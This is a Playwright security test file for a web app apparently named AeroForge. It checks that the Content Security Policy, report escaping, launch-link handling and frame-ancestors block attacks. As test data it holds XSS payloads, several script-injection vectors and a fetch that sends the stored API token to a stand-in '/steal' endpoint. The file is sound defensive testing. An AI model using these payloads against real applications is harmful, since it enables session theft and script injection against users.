/// <reference lib="dom" />
/**
 * Independent combined re-check (web + service), real browser against the LIVE service.
 * Expectations C12, C23 and part of C17 are in validation/reports/web-verification.md §6.1,
 * written and committed before this spec ran. Nothing is mocked.
 *
 *  RC1  Served UI (API origin, build CSP header + meta): injected inline script, an inline event
 *       handler, eval, new Function, string setTimeout, a javascript: URL, a data: script and an
 *       external script do not run, and the page reports CSP violations. A fetch to a foreign
 *       origin (exfiltration of sessionStorage) is blocked by connect-src.
 *  RC2  Vite dev UI: the documented dev relaxation, recorded as fact. Inline script runs; eval
 *       does not; connect-src still blocks exfiltration.
 *  RC3  Report download: a blob: URL on the UI origin, no popup, no iframe, no dialog. Markup in
 *       the project name is escaped in report.html. The file opened from disk runs nothing. The
 *       blob URL is revoked afterwards.
 *  RC4  A stale or forged launch link in a signed-in tab does not sign it out. The fragment is
 *       stripped and the session stays.
 *  RC5  Another local origin cannot frame the served UI (frame-ancestors 'none').
 *
 * Runs in the `dev` project only (playwright.config.ts matches `security.spec.ts` alone for
 * `served`); RC1, RC3 and RC5 open the served UI on the API origin themselves.
 */
import { expect, test as base, type Page } from '@playwright/test';
import { readFileSync } from 'node:fs';
import http from 'node:http';
import type { AddressInfo } from 'node:net';
import { pathToFileURL } from 'node:url';
import { API_ORIGIN, raw, readToken, signIn } from './fixtures';

const MODEL = process.env.AEROFORGE_E2E_MODEL;

const test = base.extend<{ foreign: string }>({
  // eslint-disable-next-line no-empty-pattern
  foreign: async ({}, provide) => {
    const srv = http.createServer((req, res) => {
      res.writeHead(200, { 'content-type': 'text/html' });
      const u = new URL(req.url ?? '/', 'http://x');
      const target = u.searchParams.get('frame');
      res.end(`<!doctype html><title>other local app</title>${target ? `<iframe id="f" src="${target.replace(/"/g, '')}"></iframe>` : ''}`);
    });
    await new Promise<void>((r) => srv.listen(0, '127.0.0.1', r));
    await provide(`http://127.0.0.1:${(srv.address() as AddressInfo).port}`);
    await new Promise<void>((r) => srv.close(() => r()));
  },
});

interface Injection {
  ran: string[];
  violations: string[];
  exfil: string;
}

/** Try every script-injection vector the CSP must stop; report which ran. */
async function inject(page: Page): Promise<Injection> {
  return page.evaluate(async () => {
    const w = window as unknown as Record<string, unknown>;
    const violations: string[] = [];
    document.addEventListener('securitypolicyviolation', (e) => violations.push(`${e.effectiveDirective} ${e.blockedURI}`));
    const add = (el: Element) => document.body.append(el);
    const s1 = document.createElement('script');
    s1.textContent = 'window.__rc_inline = 1';
    add(s1);
    const d = document.createElement('div');
    d.innerHTML = '<img src="/verify-recheck-missing.png" onerror="window.__rc_handler = 1">';
    add(d);
    // eval and new Function run from a later event-loop task, not inside this evaluate call:
    // Chrome's DevTools `Runtime.evaluate` allows eval for the duration of the call itself
    // (`allowUnsafeEvalBlockedByCSP`, default true), which would mask the page's CSP.
    setTimeout(() => {
      try {
        (0, eval)('window.__rc_eval = 1');
      } catch {
        /* blocked */
      }
      try {
        new Function('window.__rc_function = 1')();
      } catch {
        /* blocked */
      }
    }, 50);
    try {
      (setTimeout as unknown as (code: string, ms: number) => void)('window.__rc_timeout = 1', 0);
    } catch {
      /* blocked */
    }
    const a = document.createElement('a');
    a.href = 'javascript:window.__rc_jsurl=1';
    add(a);
    a.click();
    const s2 = document.createElement('script');
    s2.src = 'data:text/javascript,window.__rc_data=1';
    add(s2);
    const s3 = document.createElement('script');
    s3.src = 'http://127.0.0.1:9/x.js';
    add(s3);
    let exfil = 'sent';
    try {
      await fetch('http://127.0.0.1:9/steal?t=' + encodeURIComponent(sessionStorage.getItem('aeroforge.apiToken') ?? ''), { mode: 'no-cors' });
    } catch (e) {
      exfil = `blocked ${(e as Error).name}`;
    }
    await new Promise((r) => setTimeout(r, 1500));
    const keys = ['__rc_inline', '__rc_handler', '__rc_eval', '__rc_function', '__rc_timeout', '__rc_jsurl', '__rc_data'];
    return { ran: keys.filter((k) => w[k] === 1), violations, exfil };
  });
}

test('RC1: the served UI CSP stops every injected script and exfiltration', async ({ browser }) => {
  const ctx = await browser.newContext();
  const page = await ctx.newPage();
  // Chrome reports a CSP-blocked load as a request that fails with "csp" (ERR_BLOCKED_BY_CSP, never
  // sent). Port 9 has no listener, so a request that did go out would fail differently
  // (connection refused): the error text tells the two apart.
  const outcome = new Map<string, string>();
  const key = (u: string) => u.replace(/t=[^&]*/, 't=…');
  page.on('request', (q) => {
    if (new URL(q.url()).port === '9') outcome.set(key(q.url()), 'pending');
  });
  page.on('requestfailed', (q) => {
    if (new URL(q.url()).port === '9') outcome.set(key(q.url()), q.failure()?.errorText ?? '?');
  });
  page.on('response', (q) => {
    if (new URL(q.url()).port === '9') outcome.set(key(q.url()), `response ${q.status()}`);
  });
  await signIn(page, API_ORIGIN);
  const r = await inject(page);
  expect(r.ran).toEqual([]);
  expect(r.exfil).toMatch(/^blocked/);
  expect(outcome.size).toBeGreaterThan(0); // the external script load was attempted
  for (const [u, o] of outcome) expect(o, u).toMatch(/^(csp|net::ERR_BLOCKED_BY_CSP)$/);
  const dirs = r.violations.map((v) => v.split(' ')[0]);
  for (const d of ['script-src-elem', 'script-src-attr', 'script-src', 'connect-src']) expect(dirs, d).toContain(d);
  await ctx.close();
});

test('RC2: fact — the Vite dev CSP allows inline script (documented), not eval', async ({ page }) => {
  // This spec uses the plain Playwright `page`, so it signs in explicitly (fixtures.ts helper).
  await signIn(page, test.info().project.use.baseURL!);
  const r = await inject(page);
  test.info().annotations.push({ type: 'dev-csp', description: `ran: ${r.ran.join(',') || 'none'}; exfil: ${r.exfil}` });
  expect(r.ran).toContain('__rc_inline'); // SECURITY.md: the dev server relaxes the CSP
  expect(r.ran).not.toContain('__rc_eval');
  expect(r.exfil).toMatch(/^blocked/); // connect-src still holds in dev
});

test('RC3: reports are downloaded from a blob: URL, never rendered; markup is inert', async ({ browser }) => {
  if (!MODEL) throw new Error('AEROFORGE_E2E_MODEL not set — run through `npm run e2e`');
  const token = readToken();
  const auth = { Authorization: `Bearer ${token}`, 'Content-Type': 'application/json' };
  const name = 'rc3 <img src=x onerror=alert(1)><script>alert(2)</script>';
  const created = await raw('POST', '/api/projects', auth, JSON.stringify({ name, model: JSON.parse(readFileSync(MODEL, 'utf8')) }));
  expect(created.status, created.body).toBe(201);
  const pid = (JSON.parse(created.body) as { id: string }).id;
  const job = JSON.parse((await raw('POST', `/api/projects/${pid}/reports`, auth, '{}')).body) as { id: string };
  let rid: string | null = null;
  for (let i = 0; i < 240 && !rid; i++) {
    const j = JSON.parse((await raw('GET', `/api/runs/${job.id}`, auth)).body) as { state: string; result: { id: string } | null };
    if (j.state !== 'running') {
      expect(j.state).toBe('completed');
      rid = j.result!.id;
    } else await new Promise((r) => setTimeout(r, 500));
  }
  expect(rid).not.toBeNull();

  const ctx = await browser.newContext({ acceptDownloads: true });
  const page = await ctx.newPage();
  const dialogs: string[] = [];
  const popups: string[] = [];
  ctx.on('page', (p) => popups.push(p.url()));
  page.on('dialog', (d) => {
    dialogs.push(d.message());
    void d.dismiss();
  });
  await signIn(page, API_ORIGIN);
  await page.getByTestId(`project-${pid}`).click();
  await page.getByTestId('tab-report').click();
  const [download] = await Promise.all([page.waitForEvent('download'), page.getByTestId(`download-${rid}-report.html`).click()]);
  const url = download.url();
  expect(url.startsWith(`blob:${API_ORIGIN}/`)).toBe(true);
  expect(popups).toEqual([]);
  expect(await page.locator('iframe').count()).toBe(0);
  const html = readFileSync((await download.path())!, 'utf8');
  expect(html).toContain('&lt;script&gt;alert(2)&lt;/script&gt;');
  expect(html).not.toMatch(/<script/i);
  expect(html).not.toMatch(/<img[^>]*onerror/i);
  expect(html.indexOf('http-equiv="Content-Security-Policy"')).toBeLessThan(html.indexOf('<title>'));

  // revoked after ~10 s: the blob can no longer be read
  await page.waitForTimeout(11_000);
  const after = await page.evaluate(async (u) => {
    try {
      await (await fetch(u)).text();
      return 'readable';
    } catch {
      return 'revoked';
    }
  }, url);
  expect(after).toBe('revoked');

  // the downloaded file opened from disk: no script, no dialog
  const disk = await ctx.newPage();
  disk.on('dialog', (d) => {
    dialogs.push(d.message());
    void d.dismiss();
  });
  await disk.goto(pathToFileURL((await download.path())!).href);
  await disk.waitForTimeout(1500);
  expect(dialogs).toEqual([]);
  await ctx.close();
});

test('RC4: a stale or forged launch link does not sign a working tab out', async ({ page }) => {
  await signIn(page, test.info().project.use.baseURL!);
  const before = await page.evaluate(() => sessionStorage.getItem('aeroforge.apiToken'));
  expect(before).toBe(readToken());
  await page.evaluate(() => {
    location.hash = '#launch=' + 'A'.repeat(75);
  });
  await page.waitForTimeout(1500);
  expect(new URL(page.url()).hash).toBe('');
  expect(await page.evaluate(() => sessionStorage.getItem('aeroforge.apiToken'))).toBe(before);
  await expect(page.getByTestId('connection')).toHaveAttribute('data-state', 'open');
  await expect(page.getByTestId('auth-required')).toHaveCount(0);
});

test('RC5: another local origin cannot frame the served UI', async ({ browser, foreign }) => {
  const ctx = await browser.newContext();
  const page = await ctx.newPage();
  const blocked: string[] = [];
  page.on('console', (m) => {
    if (/frame-ancestors|Refused to (display|frame)/i.test(m.text())) blocked.push('csp');
  });
  await page.goto(`${foreign}/?frame=${encodeURIComponent(`${API_ORIGIN}/`)}`);
  await page.waitForTimeout(2000);
  const child = page.frames().find((f) => f !== page.mainFrame());
  expect(child).toBeDefined();
  // A blocked frame never gets the UI's document: no #root, no app title.
  const hasUi = await child!
    .evaluate(() => Boolean(document.getElementById('root')) || document.title === 'AeroForge')
    .catch(() => false);
  expect(hasUi).toBe(false);
  expect(blocked.length).toBeGreaterThan(0);
  await ctx.close();
});
